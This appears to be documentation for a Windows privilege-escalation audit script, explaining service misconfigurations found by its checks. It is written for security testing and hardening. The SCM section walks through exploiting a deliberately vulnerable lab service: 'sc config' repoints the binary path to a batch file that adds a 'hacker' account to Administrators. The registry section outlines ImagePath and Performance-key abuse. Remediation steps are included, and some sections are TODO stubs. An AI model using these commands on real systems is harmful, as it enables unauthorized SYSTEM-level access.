# Services

## SCM Permissions

### Script Output

```console
+------+------------------------------------------------+------+
| TEST | SERVICES > SCM Permissions                     | VULN |
+------+------------------------------------------------+------+
| DESC | Interact with the Service Control Manager (SCM) and   |
|      | check whether the current user can modify any         |
|      | registered service.                                   |
+------+-------------------------------------------------------+
[*] Found 1 result(s).

Name           : DVWS
ImagePath      : C:\DVWS\Vuln Service\service.exe
User           : LocalSystem
Status         : Stopped
UserCanStart   : True
UserCanRestart : True
```

### Description

In Windows, the Service Control Manager (SCM) is _a Remote Procedure Call (RPC) server_ that provides an interface for managing services on a Windows machine either locally or remotely (e.g.: maintain the database of installed services, start/stop services, enumerate services, etc.). Special permissions can be configured on services to allow low privilege users to manipulate them through the SCM. Although access rights such as `SERVICE_START` (i.e. "start a service"), can usually be given without any worry, other ones such as `SERVICE_CHANGE_CONFIG` (i.e. "change the configuration of a service") may have unintended consequences and allow a low privilege user to execute arbitrary code as SYSTEM.

### Exploitation

According to the output of the script:  
- the configuration of the `DVWS` service can be modified;
- the `DVWS` service can started;
- the `DVWS` service can restarted (i.e. it can be started and stopped).

Here are some simple steps to exploit this vulnerability:

1. __Copy a malicious executable__ to the machine (e.g.: `C:\Temp\evil.exe`) or __create a BATCH file__ (e.g.: `C:\Temp\payload.bat`).
2. Stop the service

```console
C:\Temp>net stop DVWS
The Damn Vulnerable Windows Service service is stopping..
The Damn Vulnerable Windows Service service was stopped successfully.
```

PowerShell:
```powershell
Stop-Service -Name BITS
```

3. __Change the "binary path name"__

```console
c:\Temp>sc config DVWS binpath= "C:\Windows\system32\cmd.exe /C C:\Temp\payload.bat"
[SC] ChangeServiceConfig SUCCESS
```

If the service is not configured to run as SYSTEM, you can also modify the "start name".

```console
c:\Temp>sc config DVWS obj= "LocalSystem"
[SC] ChangeServiceConfig SUCCESS
```

Here is the content of my BATCH file:
```batch
@echo off
REM Create the user "hacker" and add it the local admin group
net user hacker SuperP@ss123 /ADD
net localgroup Administrators hacker /ADD
```

ℹ️ There does not seem to be any easy way to modify the configuration of a service with PowerShell. Using WMI, you will likely get an "Access denied" error because WMI is a COM interface and, as such, implements additional access checks. The most reliable way to do this in PowerShell would be to call Win32 functions using P/Invoke.

4. __Start the service__

```console
c:\Temp>net start DVWS
The service is not responding to the control function.

More help is available by typing NET HELPMSG 2186.
```

ℹ️ If you get the error code `2186`, this is perfectly fine. It means `The service is not responding to the control function`. Service binaries are supposed to implement special functions that the SCM uses to control it (e.g.: start/stop). Here we replaced the target binary with `cmd.exe`, which does not implement these control functions, hence the error.

PowerShell:
```powershell
Start-Service -Name DVWS
```

5. __Make sure the "exploit" worked__

```console
c:\Temp>net localgroup Administrators
Alias name     Administrators
Comment        Administrators have complete and unrestricted access to the computer/domain

Members

-------------------------------------------------------------------------------
Administrator
hacker
Lab-Admin
The command completed successfully.
```

6. __Cleanup__

```console
c:\Temp>sc config DVWS binpath= "C:\DVWS\Vuln Service\service.exe"
[SC] ChangeServiceConfig SUCCESS

c:\Temp>sc config DVWS obj= "NT AUTHORITY\LocalService" password= ""
[SC] ChangeServiceConfig SUCCESS

C:\Temp>net start DVWS
The Damn Vulnerable Windows Service service is starting.
The Damn Vulnerable Windows Service service was started successfully.
```

### Remediation

1. Open the Microsoft Management Console (MMC).
2. Add the "Security Templates" snap-in.
3. Under the "Templates" node, create a new template (Right-click > "New Template...")
4. Expand the "System Services" node and double-click the vulnerable service.
5. Click "Edit Security..." and, in the window, review the permissions.
6. Click OK to close all the windows and save the template (Template node > right-click > Save).
7. Add the "Security Configuration and Analysis" snap-in".
8. Right-click and the snap-in and "Open Database".
9. Import the template that has just been created.
10. Right-click the snap-in and "Analyze Computer Now". A red cross should be displayed on the service name. This means that the current configuration does not match the new configuration.
11. Apply the new configuration by right-clicking the snap-in and selecting "Configure Computer Now" in the menu.

## Registry Permissions

### Script Output

```console
+------+------------------------------------------------+------+
| TEST | SERVICES > Registry Permissions                | VULN |
+------+------------------------------------------------+------+
| DESC | Parse the registry and check whether the current user |
|      | can modify the configuration of any registered        |
|      | service.                                              |
+------+-------------------------------------------------------+
[+] Found 1 result(s).

Name              : SomeService
ImagePath         : C:\MyService\service.exe
User              : NT AUTHORITY\LocalService
ModifiablePath    : {Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\SomeService}
IdentityReference : NT AUTHORITY\Authenticated Users
Permissions       : {ReadControl, AppendData/AddSubdirectory, ReadData/ListDirectory}
Status            : Running
UserCanStart      : True
UserCanRestart    : False
```

### Description

On Windows, the configuration of each installed service is saved in the registry under the key `HKLM\SYSTEM\CurrentControlSet\Services`. For example, if the name of a given service is `SomeService`, a registry key with the same name is created: `HKLM\SYSTEM\CurrentControlSet\Services\SomeService`, and is populated with some mandatory sub-keys and values. Since registry keys are securable objects, fine-grained access rights can be configured (in a similar way to file system folders for example). This means that low privilege users could be granted special permissions that are not present by default. Such permissions would allow low privilege users to alter the configuration of an existing service and therefore escalate their privileges.

### Exploitation

Exploitation depends on the rights that are reported by the script.

- `WriteData/AddFile` rights - In this case, a user can simply modify the `ImagePath` and `ObjectName` values, and execute an arbitrary file as SYSTEM.

- `AppendData/AddSubdirectory` rights - In this case, a user can create a `Performance` sub-key and make the WMI service load a specifically crafted DLL with SYSTEM privileges as described [here](https://itm4n.github.io/windows-registry-rpceptmapper-eop/).

⚠️ In both cases, the Service Control Manager needs to load the new configuration from the registry, which means that a service restart is required. The `UserCanStart` and `UserCanRestart` values that are reported by the script are here to help you quickly see if the current user can either start or restart the service. If the current user does not have the ability to restart the service, a machine reboot will be required.

### Remediation

:construction: TODO :construction:

## Binary Permissions

### Script Output

:construction: TODO :construction:

### Description

:construction: TODO :construction:

### Exploitation

:construction: TODO :construction:

### Remediation

:construction: TODO :construction:

## Unquoted Path

### Script Output

:construction: TODO :construction:

### Description

:construction: TODO :construction:

### Exploitation

:construction: TODO :construction:

### Remediation

:construction: TODO :construction:
